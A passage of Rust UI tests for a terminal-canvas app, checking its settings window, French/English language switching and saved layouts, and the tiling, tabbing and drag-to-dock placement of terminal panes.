    h.get_by_label("Even grid").click();
    steps(&mut h, 2);
    assert_eq!(settings_of(&h).placement, Placement::Grid);
}

#[test]
fn the_gear_stays_in_reach_in_a_narrow_window() {
    let dir = temp_dir("settings-narrow");
    let mut h = harness(&dir);
    for (k, name) in ["api", "web", "db", "worker"].iter().enumerate() {
        add_card(&mut h, name, pos2(600.0 * k as f32, 0.0));
    }
    h.state_mut().agent_failed("no wsl");
    h.set_size(Vec2::new(700.0, 600.0));
    steps(&mut h, 4);
    let gear = h.get_by_label("Réglages").rect();
    assert!(h.ctx.content_rect().contains_rect(gear), "{gear:?}");
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    assert!(h.state().settings_open());
}

/// The language changes while the window shows Layout: the section stays, its title and the
/// sidebar follow at once, and General then shows the new choice.
#[test]
fn the_language_can_change_while_the_settings_show_another_section() {
    use tcanvas::features::settings::{Language, Section, Settings};
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting.
    }
    let dir = temp_dir("settings-language-layout");
    let mut h = harness(&dir);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![Event::OpenSettings(Section::Layout)]);
    steps(&mut h, 3);
    assert_eq!(h.get_all_by_label("Disposition").count(), 2, "opens on Layout: its row, and its title");
    let close = widget_rect(&h, "Fermer les réglages");
    let english = Settings { language: Language::En, ..settings_of(&h) };
    h.state_mut().dispatch(vec![Event::SetSettings(english)]);
    steps(&mut h, 3);
    assert_eq!(i18n::lang(), Lang::En);
    assert_eq!(h.get_all_by_label("Layout").count(), 2, "still on Layout, in English");
    h.get_by_label("Where a new terminal goes");
    assert!(h.query_by_label("Disposition").is_none() && h.query_by_label("Général").is_none());
    assert_eq!(widget_rect(&h, "Close the settings"), close, "the window does not move");
    h.get_by_label("General").click();
    steps(&mut h, 3);
    assert_eq!(h.get_all_by_label("General").count(), 2);
    combo(&h, "English");
    assert_eq!(widget_rect(&h, "Close the settings"), close, "nor from one section to the other");
    h.get_by_label("Layout").click();
    steps(&mut h, 3);
    assert_eq!(widget_rect(&h, "Close the settings"), close);
    let _ = std::fs::remove_dir_all(&dir);
}

/// French saved, English shown so far (as the system's would be): the app starts in French, before
/// anything is drawn.
#[test]
fn a_saved_french_wins_over_the_language_shown_so_far() {
    use tcanvas::features::settings::Language;
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting.
    }
    let dir = temp_dir("settings-language-saved-fr");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("layout.json"), r#"{"version":3,"cards":[],"projects":[],"wires":[],"settings":{"language":"fr"}}"#).unwrap();
    let mut h = harness_in(&dir, Lang::En);
    steps(&mut h, 2);
    assert_eq!((settings_of(&h).language, i18n::lang()), (Language::Fr, Lang::Fr));
    assert!(h.query_by_label("Settings").is_none());
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    combo(&h, "Français");
    let _ = std::fs::remove_dir_all(&dir);
}

/// A layout saved before the setting existed: the system's language (here, the one the test set)
/// and the other settings as they were; saved again, it says "system".
#[test]
fn a_layout_saved_before_the_language_setting_keeps_the_systems_language() {
    use tcanvas::features::settings::{Language, Placement};
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting.
    }
    let dir = temp_dir("settings-language-older");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("layout.json"), r#"{"version":3,"cards":[],"projects":[],"wires":[],"settings":{"placement":"grid","keep":0.7}}"#).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 2);
    assert_eq!((settings_of(&h).language, settings_of(&h).placement), (Language::System, Placement::Grid));
    assert_eq!(i18n::lang(), Lang::Fr, "nothing chosen: the language stays");
    assert!(h.query_by_label("disposition non chargée").is_none() && h.query_by_label("layout not loaded").is_none());
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    let system = i18n::texts(i18n::system()).language_name;
    combo(&h, &format!("Langue du système ({system})"));
    h.state_mut().save_now();
    let saved: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(dir.join("layout.json")).unwrap()).unwrap();
    assert_eq!(saved["settings"]["language"], "system");
    assert_eq!(saved["settings"]["placement"], "grid");
    let _ = std::fs::remove_dir_all(&dir);
}

/// A saved language in a layout that cannot be read: the interface shows that language while
/// loading (`what_loading_says_is_in_the_chosen_language`), so the settings must say it too, or the
/// list shows another choice than the screen, and the next save forgets it.
#[test]
fn a_language_read_from_an_unreadable_layout_is_also_the_one_in_the_settings() {
    use tcanvas::features::settings::Language;
    if i18n::forced().is_some() {
        return; // TCANVAS_LANG wins over the setting.
    }
    let dir = temp_dir("settings-language-corrupt");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("layout.json"), r#"{"settings":{"language":"en"},"cards":"not a list"}"#).unwrap();
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert_eq!(i18n::lang(), Lang::En);
    assert_eq!(settings_of(&h).language, Language::En, "the screen is in English: so is the setting");
    h.get_by_label("Settings").click();
    steps(&mut h, 3);
    combo(&h, "English");
    h.state_mut().save_now();
    let saved: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(dir.join("layout.json")).unwrap()).unwrap();
    assert_eq!(saved["settings"]["language"], "en", "kept for the next start");
    let _ = std::fs::remove_dir_all(&dir);
}

/// 700 x 600, the smallest window the app is tested in: each section of the window, in each
/// language, fits on screen, and the close button closes it.
#[test]
fn the_settings_window_fits_a_small_window_in_both_languages() {
    use tcanvas::features::settings::Section;
    let fr = ["Général", "Disposition", "Fermer les réglages", "Langue de l'interface", "Où va un nouveau terminal", "Plus petite tuile avant qu'un nouveau terminal devienne un onglet"];
    let en = ["General", "Layout", "Close the settings", "Language of the interface", "Where a new terminal goes", "Smallest tile before a new terminal becomes a tab"];
    for (lang, labels) in [(Lang::Fr, fr), (Lang::En, en)] {
        let dir = temp_dir(&format!("settings-small-{lang:?}"));
        let mut h = harness_in(&dir, lang);
        h.set_size(Vec2::new(700.0, 600.0));
        steps(&mut h, 3);
        let screen = h.ctx.content_rect();
        let costs: &[&str] = if lang == Lang::Fr { &["Coûts", "Ajouter un modèle", "Revenir aux prix par défaut"] } else { &["Costs", "Add a model", "Reset to the defaults"] };
        for (section, shown) in [(Section::General, &labels[..4]), (Section::Layout, &[labels[0], labels[1], labels[2], labels[4], labels[5]][..]), (Section::Costs, costs)] {
            h.state_mut().dispatch(vec![Event::OpenSettings(section)]);
            steps(&mut h, 4);
            for label in shown {
                for node in h.get_all_by_label(label) {
                    assert!(screen.contains_rect(node.rect()), "{lang:?} {section:?}: {label} at {:?} out of {screen:?}", node.rect());
                }
            }
            // The last line of the section is on screen too.
            if section == Section::Layout {
                let min_tile = if lang == Lang::Fr { "40 colonnes × 10 lignes" } else { "40 columns × 10 rows" };
                let rect = combo(&h, min_tile).rect();
                assert!(screen.contains_rect(rect), "{lang:?}: the smallest tile's list at {rect:?}");
            }
            h.get_by_label(labels[2]).click();
            steps(&mut h, 3);
            assert!(!h.state().settings_open(), "{lang:?} {section:?}: closed by its button");
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}

// --- Tiles ----------------------------------------------------------------------------------

/// A project with no terminal yet, open, in a usual window (1440 x 900): room for two terminals
/// side by side and a third under the second, with the smallest tile of the default settings.
fn tiles_scene(h: &mut Harness<'_, App>) -> String {
    h.set_size(Vec2::new(1440.0, 900.0));
    let project = add_project(h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(project.clone())]);
    steps(h, 2);
    project
}

/// A new terminal from the header's button: it gets the keyboard.
fn new_terminal(h: &mut Harness<'_, App>) -> String {
    h.get_by_label("Terminal").click();
    steps(h, 3);
    h.state().world.focused.clone().expect("the new terminal has the keyboard")
}

fn close_enough(a: f32, b: f32) -> bool {
    (a - b).abs() < 2.0
}

#[test]
fn one_terminal_fills_the_room_and_a_second_one_takes_forty_percent_beside_it() {
    let dir = temp_dir("tiles-split");
    let mut h = harness(&dir);
    tiles_scene(&mut h);
    let a = new_terminal(&mut h);
    let room = h.state().room();
    let alone = screen_of(&h, &a);
    assert_eq!(alone, room.shrink(8.0), "the whole room, but a margin");
    assert!(h.query_by_label("Ouvrir un terminal").is_none());

    let b = new_terminal(&mut h);
    let (ra, rb) = (screen_of(&h, &a), screen_of(&h, &b));
    assert!(rb.min.x > ra.max.x && close_enough(ra.min.y, rb.min.y) && close_enough(ra.height(), rb.height()), "side by side: {ra:?} {rb:?}");
    let inner = room.width() - 8.0;
    assert!(close_enough(ra.width() + 8.0, 0.6 * inner) && close_enough(rb.width() + 8.0, 0.4 * inner), "60/40: {ra:?} {rb:?}");
    assert_eq!(rb.min.x - ra.max.x, 8.0, "a gap between them");
}

#[test]
fn on_a_usual_screen_three_terminals_give_one_large_left_and_two_stacked_right() {
    let dir = temp_dir("tiles-usual");
    let mut h = harness(&dir);
    h.set_size(Vec2::new(1440.0, 900.0));
    let project = add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(project.clone())]);
    steps(&mut h, 2);
    let a = new_terminal(&mut h);
    let b = new_terminal(&mut h);
    let inner = h.state().room().width() - 8.0;
    let (ra, rb) = (screen_of(&h, &a), screen_of(&h, &b));
    assert!(rb.min.x > ra.max.x && close_enough(ra.height(), rb.height()), "side by side: {ra:?} {rb:?}");
    assert!(close_enough(ra.width() + 8.0, 0.6 * inner) && close_enough(rb.width() + 8.0, 0.4 * inner), "60/40: {ra:?} {rb:?}");
    // The new one has the keyboard: the third splits it, stacked.
    let c = new_terminal(&mut h);
    let (a2, rb, rc) = (screen_of(&h, &a), screen_of(&h, &b), screen_of(&h, &c));
    assert_eq!(a2, ra, "the large one stays");
    assert!(close_enough(rb.min.x, rc.min.x) && close_enough(rb.width(), rc.width()) && rc.min.y > rb.max.y, "stacked on the right: {rb:?} {rc:?}");
    assert!(rb.min.x > ra.max.x && rb.height() > rc.height(), "{rb:?} {rc:?}");
    let leaves = h.state().world.project(&project).unwrap().tiles.layout(h.state().room()).leaves.len();
    assert_eq!(leaves, 3, "three tiles, no tab");
}

#[test]
fn a_third_terminal_splits_the_focused_one_and_closing_gives_the_room_back() {
    let dir = temp_dir("tiles-third");
    let mut h = harness(&dir);
    tiles_scene(&mut h);
    let a = new_terminal(&mut h);
    let b = new_terminal(&mut h);
    let whole_b = screen_of(&h, &b);
    // Back to the first one: the next terminal splits it, not the last one.
    let at = screen_of(&h, &a).center();
    click_at(&mut h, at);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()));
    let before = screen_of(&h, &a);
    let c = new_terminal(&mut h);
    let (ra, rc) = (screen_of(&h, &a), screen_of(&h, &c));
    assert!(before.contains_rect(ra) && before.contains_rect(rc), "both in the first one's tile: {before:?} -> {ra:?} {rc:?}");
    assert_eq!(screen_of(&h, &b), whole_b, "the other one does not move");

    // Closed: its room goes back to the one it was split from.
    let at = close_button(&h, &c);
    click_at(&mut h, at);
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    assert!(h.state().world.card(&c).is_none());
    assert_eq!(screen_of(&h, &a), before, "the first one gets its room back");
    let at = close_button(&h, &b);
    click_at(&mut h, at);
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    assert_eq!(screen_of(&h, &a), h.state().room().shrink(8.0), "alone again: the whole room");
}

#[test]
fn dragging_the_line_between_two_terminals_resizes_them_and_a_double_click_evens_them() {
    let dir = temp_dir("tiles-splitter");
    let mut h = harness(&dir);
    let project = tiles_scene(&mut h);
    let a = new_terminal(&mut h);
    h.state_mut().dispatch(vec![Event::RenameCard(a.clone(), Some("api".into()))]);
    let b = new_terminal(&mut h);
    h.state_mut().dispatch(vec![Event::RenameCard(b.clone(), Some("web".into()))]);
    steps(&mut h, 2);
    let line = widget_rect(&h, "Ligne entre api et web");
    let (ra, rb) = (screen_of(&h, &a), screen_of(&h, &b));
    assert!(line.min.x <= ra.max.x && line.max.x >= rb.min.x, "over the gap: {line:?}");
    h.hover_at(line.center());
    steps(&mut h, 2);
    assert_eq!(cursor(&h), egui::CursorIcon::ResizeHorizontal);

    let room = h.state().room();
    let to = pos2(room.min.x + 0.4 * room.width(), line.center().y);
    drag(&mut h, line.center(), to);
    let ratio = |h: &Harness<'_, App>| match h.state().world.project(&project).unwrap().tiles.root {
        Some(tcanvas::features::tiles::Node::Split { ratio, .. }) => ratio,
        _ => panic!("two tiles"),
    };
    assert!((ratio(&h) - 0.4).abs() < 0.02, "{}", ratio(&h));
    assert!(screen_of(&h, &a).width() < ra.width() - 200.0 && screen_of(&h, &b).width() > rb.width() + 200.0, "resized");
    assert!(h.state().cards.written(&a).is_empty() && h.state().cards.written(&b).is_empty(), "nothing typed into the terminals");

    // Never below the smallest tile (40 columns) while there is room for it: dragged all the way,
    // the line stops there.
    let line = widget_rect(&h, "Ligne entre api et web");
    drag(&mut h, line.center(), pos2(room.min.x + 2.0, line.center().y));
    let least = tcanvas::features::tiles::min_tile(Default::default(), h.state().world.cell).x / (room.width() - 8.0);
    assert!((ratio(&h) - least).abs() < 1e-3, "{} {least}", ratio(&h));

    // A double click: the same room on each side.
    let p = widget_rect(&h, "Ligne entre api et web").center();
    for _ in 0..2 {
        h.drag_at(p);
        h.step();
        h.drop_at(p);
        h.step();
    }
    steps(&mut h, 2);
    assert_eq!(ratio(&h), 0.5);
    assert!(close_enough(screen_of(&h, &a).width(), screen_of(&h, &b).width()));
}

#[test]
fn the_line_between_terminals_is_named_in_english_too() {
    let dir = temp_dir("tiles-splitter-en");
    let mut h = harness_in(&dir, Lang::En);
    tiles_scene(&mut h);
    let a = new_terminal(&mut h);
    let b = new_terminal(&mut h);
    for (id, name) in [(a, "api"), (b, "web")] {
        h.state_mut().dispatch(vec![Event::RenameCard(id, Some(name.into()))]);
    }
    steps(&mut h, 2);
    assert!(h.query_by_label("Line between api and web").is_some());
}

#[test]
fn a_terminal_that_would_make_a_tile_too_small_becomes_a_tab_shown_in_the_header() {
    let dir = temp_dir("tiles-tab");
    let mut h = harness(&dir);
    let project = add_project(&mut h, "api", Rect::from_min_size(Pos2::ZERO, Vec2::new(1200.0, 800.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(project.clone())]);
    // A small window: neither 40 % of the width nor of the height holds 40 columns by 10 rows.
    h.set_size(Vec2::new(900.0, 560.0));
    steps(&mut h, 2);
    let a = new_terminal(&mut h);
    h.state_mut().dispatch(vec![Event::RenameCard(a.clone(), Some("api".into()))]);
    let b = new_terminal(&mut h);
    steps(&mut h, 2);
    assert_eq!(h.state().world.project(&project).unwrap().tiles.layout(h.state().room()).leaves.len(), 1, "one tile");
    assert_eq!(screen_of(&h, &b), h.state().room().shrink(8.0), "the new one shows, in the whole room");
    assert!(h.state().world.card(&a).unwrap().screen.is_none(), "the other one waits behind it");
    h.get_by_label("Onglet api").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()), "a click on its tab shows it, with the keyboard");
    screen_of(&h, &a);
    assert!(h.query_by_label("Onglet api").is_none() && h.state().world.card(&b).unwrap().screen.is_none());
}

// --- Arranging the tiles: dragging title bars, tabs, choosing where, the Layout menu ------------

/// A project open in a wide window, with a terminal per name, each renamed.
fn b2a_scene(h: &mut Harness<'_, App>, names: &[&str]) -> (String, Vec<String>) {
    let project = tiles_scene(h);
    let ids = names
        .iter()
        .map(|name| {
            let id = new_terminal(h);
            h.state_mut().dispatch(vec![Event::RenameCard(id.clone(), Some(name.to_string()))]);
            id
        })
        .collect();
    steps(h, 2);
    (project, ids)
}

fn b2a_tiles(h: &Harness<'_, App>, project: &str) -> tcanvas::features::tiles::Tiles {
    h.state().world.project(project).expect("the project").tiles.clone()
}

/// A spot of the card's title bar with nothing else on it.
fn b2a_title(h: &Harness<'_, App>, id: &str) -> Pos2 {
    let r = screen_of(h, id);
    pos2(r.min.x + 160.0, r.min.y + tcanvas::features::terminal_card::TITLE_H / 2.0)
}

#[test]
fn a_title_bar_dragged_to_an_edge_docks_there_and_to_the_middle_swaps() {
    use tcanvas::features::tiles::{Dir, Node};
    let dir = temp_dir("b2a-drag");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    let ra = screen_of(&h, &a);
    // Under the first one: a column, the dragged one below. The preview shows where it lands: the
    // bottom half of the whole room once it left its own tile, not a quarter.
    let (from, to) = (b2a_title(&h, &b), pos2(ra.center().x, ra.max.y - 30.0));
    h.drag_at(from);
    h.step();
    for k in 1..=10 {
        h.hover_at(from + (to - from) * (k as f32 / 10.0));
        h.step();
    }
    let preview = h.state().cards.drop_preview().expect("a preview");
    h.drop_at(to);
    steps(&mut h, 2);
    assert_eq!(b2a_tiles(&h, &project).root, Some(Node::split(Dir::Column, 0.5, Node::leaf(a.clone()), Node::leaf(b.clone()))));
    let (ra, rb) = (screen_of(&h, &a), screen_of(&h, &b));
    assert_eq!(preview, rb, "the preview was the tile it got");
    assert!(rb.min.y > ra.max.y && close_enough(ra.min.x, rb.min.x), "stacked: {ra:?} {rb:?}");
    assert!(h.state().cards.dragging_tile().is_none());
    // In the middle of the other one: they trade places.
    let from = b2a_title(&h, &b);
    drag(&mut h, from, ra.center());
    assert_eq!(b2a_tiles(&h, &project).root, Some(Node::split(Dir::Column, 0.5, Node::leaf(b.clone()), Node::leaf(a.clone()))));
    assert_eq!(screen_of(&h, &b), ra);
    // On itself, or between the tiles: nothing.
    let before = b2a_tiles(&h, &project);
    let from = b2a_title(&h, &b);
    let to = screen_of(&h, &b).center();
    drag(&mut h, from, to);
    let gap = pos2(ra.center().x, (screen_of(&h, &b).max.y + screen_of(&h, &a).min.y) / 2.0);
    let from = b2a_title(&h, &b);
    drag(&mut h, from, gap);
    // Pressed on the cross: nothing moves.
    let (from, to) = (close_button(&h, &b), screen_of(&h, &a).center());
    drag(&mut h, from, to);
    assert_eq!(b2a_tiles(&h, &project), before);
    // A click on the title bar still gives the keyboard.
    h.state_mut().dispatch(vec![Event::Unfocus]);
    let at = b2a_title(&h, &a);
    click_at(&mut h, at);
    assert_eq!(h.state().world.focused.as_deref(), Some(a.as_str()));
}

#[test]
fn escape_cancels_a_drag_without_reaching_the_terminal() {
    let dir = temp_dir("b2a-drag-escape");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    h.state_mut().dispatch(vec![Event::FocusCard(a.clone())]);
    steps(&mut h, 2);
    let before = b2a_tiles(&h, &project);
    let (from, to) = (b2a_title(&h, &b), screen_of(&h, &a).left_center() + Vec2::new(20.0, 0.0));
    h.drag_at(from);
    h.step();
    for k in 1..=10 {
        h.hover_at(from + (to - from) * (k as f32 / 10.0));
        h.step();
    }
    assert_eq!(h.state().cards.dragging_tile(), Some(b.as_str()), "dragging");
    h.key_press(Key::Escape);
    steps(&mut h, 2);
    assert!(h.state().cards.dragging_tile().is_none());
    h.drop_at(to);
    steps(&mut h, 2);
    assert_eq!(b2a_tiles(&h, &project), before, "nothing moved");
    assert!(h.state().cards.written(&a).is_empty(), "Escape never reached the terminal");
}

#[test]
fn tabs_go_left_to_right_a_click_shows_one_and_the_cross_closes_the_shown_one() {
    use tcanvas::features::tiles::{Place, Spot};
    let dir = temp_dir("b2a-tabs");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    let mut tabs = vec![a.clone()];
    for name in ["web", "db"] {
        h.state_mut().dispatch(vec![Event::NewCardAt(Place::At(Spot::Tab))]);
        steps(&mut h, 2);
        let id = h.state().world.focused.clone().expect("the new tab has the keyboard");
        h.state_mut().dispatch(vec![Event::RenameCard(id.clone(), Some(name.into()))]);
        tabs.push(id);
    }
    steps(&mut h, 2);
    assert_eq!(b2a_tiles(&h, &project).layout(h.state().room()).leaves.len(), 1, "one tile, three tabs");
    // The middle one shown: drawn between the two others, not over the first one.
    h.get_by_label("Onglet web").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(tabs[1].as_str()), "a click on a tab shows it, with the keyboard");
    let (first, last) = (widget_rect(&h, "Onglet api"), widget_rect(&h, "Onglet db"));
    assert!(last.min.x - first.max.x > 40.0, "room for the shown one between them: {first:?} {last:?}");
    let close = close_button(&h, &tabs[1]);
    assert!(last.max.x < close.x - 14.0, "the tabs stop before the cross");
    // A narrow tile: the tabs that do not fit go behind +N, the cross still closes the shown one.
    for name in ["cache", "search", "mail", "worker-queue-consumer", "application-logs"] {
        h.state_mut().dispatch(vec![Event::NewCardAt(Place::At(Spot::Tab))]);
        steps(&mut h, 2);
        let id = h.state().world.focused.clone().unwrap();
        h.state_mut().dispatch(vec![Event::RenameCard(id.clone(), Some(name.into()))]);
        tabs.push(id);
    }
    h.set_size(Vec2::new(480.0, 700.0));
    steps(&mut h, 3);
    let shown = h.state().world.focused.clone().unwrap();
    let more = h.get_by_label_contains("autres onglets à côté de application-logs").rect();
    assert!(more.max.x < close_button(&h, &shown).x - 14.0, "{more:?}");
    let at = close_button(&h, &shown);
    click_at(&mut h, at);
    h.get_by_label("Fermer").click();
    steps(&mut h, 3);
    assert!(h.state().world.card(&shown).is_none(), "the shown tab closed");
    assert_eq!(b2a_tiles(&h, &project).cards().len(), 7);
    // A hidden tab is in the menu of +N.
    h.get_by_label_contains("autres onglets à côté de").click();
    steps(&mut h, 3);
    h.get_by_label("Onglet web").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.focused.as_deref(), Some(tabs[1].as_str()));
}

#[test]
fn a_tab_dragged_out_of_its_tile_moves_its_terminal() {
    use tcanvas::features::tiles::{Place, Spot};
    let dir = temp_dir("b2a-tab-drag");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api"]);
    h.state_mut().dispatch(vec![Event::NewCardAt(Place::At(Spot::Tab))]);
    steps(&mut h, 2);
    let b = h.state().world.focused.clone().unwrap();
    h.state_mut().dispatch(vec![Event::RenameCard(b.clone(), Some("web".into())), Event::GoToCard(b.clone())]);
    steps(&mut h, 2);
    // The hidden one, dragged to the right edge of its own tile: out of it, on that side.
    let tab = widget_rect(&h, "Onglet api").center();
    let tile = screen_of(&h, &b);
    drag(&mut h, tab, pos2(tile.max.x - 30.0, tile.center().y));
    let layout = b2a_tiles(&h, &project).layout(h.state().room());
    assert_eq!(layout.leaves.len(), 2, "two tiles now");
    assert!(screen_of(&h, &ids[0]).min.x > screen_of(&h, &b).max.x, "the dragged one on the right");
}

#[test]
fn choose_each_time_creates_the_terminal_only_once_a_zone_is_picked() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("b2a-ask");
    let mut h = harness(&dir);
    let project = tiles_scene(&mut h);
    h.state_mut().world.settings.placement = Placement::Ask;
    // An empty project: no zones, the terminal fills the room.
    let a = new_terminal(&mut h);
    assert_eq!(screen_of(&h, &a), h.state().room().shrink(8.0));
    // Then the zones over the active one.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), 1, "not created yet");
    assert!(h.state().cards.asking_place());
    for zone in ["À gauche", "À droite", "Au-dessus", "En dessous", "En onglet ici", "Annuler le nouveau terminal"] {
        assert!(h.query_by_label(zone).is_some(), "{zone}");
    }
    h.get_by_label("À droite").click();
    steps(&mut h, 3);
    let b = h.state().world.focused.clone().expect("created, with the keyboard");
    assert_ne!(a, b);
    assert!(screen_of(&h, &b).min.x > screen_of(&h, &a).max.x, "on the right");
    assert!(h.query_by_label("À droite").is_none(), "the zones are gone");
    // Cancel, or Escape: nothing created, nothing typed.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    h.get_by_label("Annuler le nouveau terminal").click();
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::NewCard { project: None, command: Some("htop".into()), setup: None, cwd: None }]);
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().cards.asking_place());
    assert_eq!(b2a_tiles(&h, &project).cards(), [a.clone(), b.clone()]);
    assert!(h.state().cards.written(&b).is_empty(), "Escape stayed with the zones");
    // As a tab.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    h.get_by_label("En onglet ici").click();
    steps(&mut h, 3);
    assert_eq!(b2a_tiles(&h, &project).layout(h.state().room()).leaves.len(), 2, "a tab of the active one");
}

#[test]
fn choose_each_time_asks_only_for_a_terminal_asked_for_by_hand_in_the_open_project() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("b2a-ask-only-by-hand");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api"]);
    let other = add_project(&mut h, "blog", Rect::from_min_size(Pos2::ZERO, Vec2::new(800.0, 600.0)));
    h.state_mut().dispatch(vec![Event::NewCard { project: Some(other.clone()), command: None, setup: None, cwd: None }]);
    steps(&mut h, 2);
    h.state_mut().dispatch(vec![Event::EnterSpace(project.clone())]);
    steps(&mut h, 2);
    h.state_mut().world.settings.placement = Placement::Ask;
    // Another project's ("New terminal here" in the rail): created there at once.
    h.state_mut().dispatch(vec![Event::NewCard { project: Some(other.clone()), command: None, setup: None, cwd: None }]);
    steps(&mut h, 3);
    assert!(!h.state().cards.asking_place());
    assert_eq!(b2a_tiles(&h, &other).cards().len(), 2, "created in the other project");
    h.state_mut().dispatch(vec![Event::EnterSpace(project.clone())]);
    steps(&mut h, 2);
    // One asked for by hand waits; a worktree's terminal opening meanwhile is created by the
    // setting and the first one still waits.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    h.state_mut().dispatch(vec![Event::NewCard { project: Some(project.clone()), command: Some("claude".into()), setup: None, cwd: Some("/home/me/api-fix".into()) }]);
    steps(&mut h, 3);
    assert_eq!(b2a_tiles(&h, &project).cards().len(), 2, "the worktree's terminal is there");
    assert!(h.state().cards.asking_place(), "the first one still waits");
    // A second one by hand meanwhile does not replace it either.
    h.state_mut().dispatch(vec![Event::NewCardAt(tcanvas::features::tiles::Place::Ask)]);
    steps(&mut h, 3);
    assert_eq!(b2a_tiles(&h, &project).cards().len(), 3);
    h.get_by_label("À gauche").click();
    steps(&mut h, 3);
    assert!(!h.state().cards.asking_place());
    assert_eq!(b2a_tiles(&h, &project).cards().len(), 4, "the waiting one created at last");
    let _ = ids;
}

#[test]
fn a_drag_on_the_ask_zones_moves_no_tile_and_full_screen_they_cover_the_terminal_in_view() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("b2a-ask-drag");
    let mut h = harness(&dir);
    let (project, ids) = b2a_scene(&mut h, &["api", "web"]);
    let (a, b) = (ids[0].clone(), ids[1].clone());
    h.state_mut().world.settings.placement = Placement::Ask;
    h.state_mut().dispatch(vec![Event::FocusCard(a.clone())]);
    steps(&mut h, 2);
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    let before = b2a_tiles(&h, &project);
    let (from, to) = (b2a_title(&h, &a), screen_of(&h, &b).center());
    drag(&mut h, from, to);
    assert!(h.state().cards.dragging_tile().is_none() && h.state().cards.drop_preview().is_none());
    assert_eq!(b2a_tiles(&h, &project), before, "no tile moved under the zones");
    h.get_by_label("Annuler le nouveau terminal").click();
    steps(&mut h, 3);
    // Full screen on the second one: the zones cover it, and the new one goes next to it.
    h.state_mut().world.tiles_mut(&project).unwrap().full_screen = Some(b.clone());
    h.state_mut().dispatch(vec![Event::FocusCard(a.clone())]);
    steps(&mut h, 2);
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    let zone = widget_rect(&h, "En onglet ici");
    assert!(h.state().room().shrink(10.0).contains(zone.center()) && (zone.center().x - h.state().room().center().x).abs() < 10.0, "over the whole room: {zone:?}");
    h.get_by_label("En onglet ici").click();
    steps(&mut h, 3);
    let tiles = b2a_tiles(&h, &project);
    let c = tiles.cards().into_iter().find(|c| c != &a && c != &b).expect("created");
    assert_eq!(tiles.layout(h.state().room()).leaf_of(&c).map(|l| l.tabs.clone()), Some(vec![b.clone(), c.clone()]), "a tab of the full screen one");
}

/// A terminal that waits for its place leaves the reply open; it closes once the terminal exists.
#[test]
fn a_terminal_waiting_for_its_place_leaves_the_reply_open_until_created() {
    let dir = temp_dir("reply-ask");
    let mut h = harness(&dir);
    reply_scene(&mut h);
    h.state_mut().world.settings.placement = tcanvas::features::settings::Placement::Ask;
    open_reply(&mut h, "shop");
    steps(&mut h, 40);
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    assert!(h.state().world.replying_to.is_some(), "still open while it waits");
    h.get_by_label("Annuler le nouveau terminal").click();
    steps(&mut h, 3);
    assert!(h.state().world.replying_to.is_some(), "cancelled: the reply is still there");
    let count = h.state().world.cards.len();
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    h.get_by_label("À droite").click();
    steps(&mut h, 45);
    assert_eq!(h.state().world.cards.len(), count + 1);
    assert!(h.state().world.replying_to.is_none(), "created: the reply closed");
    assert_eq!(h.state().world.focused, h.state().world.cards.last().map(|c| c.id.clone()), "with the keyboard");
}

#[test]
fn the_arrow_of_terminal_places_one_terminal_as_said() {
    use tcanvas::features::tiles::{Dir, Node};
    let dir = temp_dir("b2a-arrow");
    let mut h = harness(&dir);
    h.set_size(Vec2::new(2200.0, 1400.0));
    let (project, ids) = b2a_scene(&mut h, &["api"]);
    let a = ids[0].clone();
    let open = |h: &mut Harness<'_, App>| {
        h.get_by_label("Commandes du projet api").click();
        steps(h, 3);
    };
    open(&mut h);
    assert!(h.query_by_label("Par défaut : diviser l'actif").is_some());
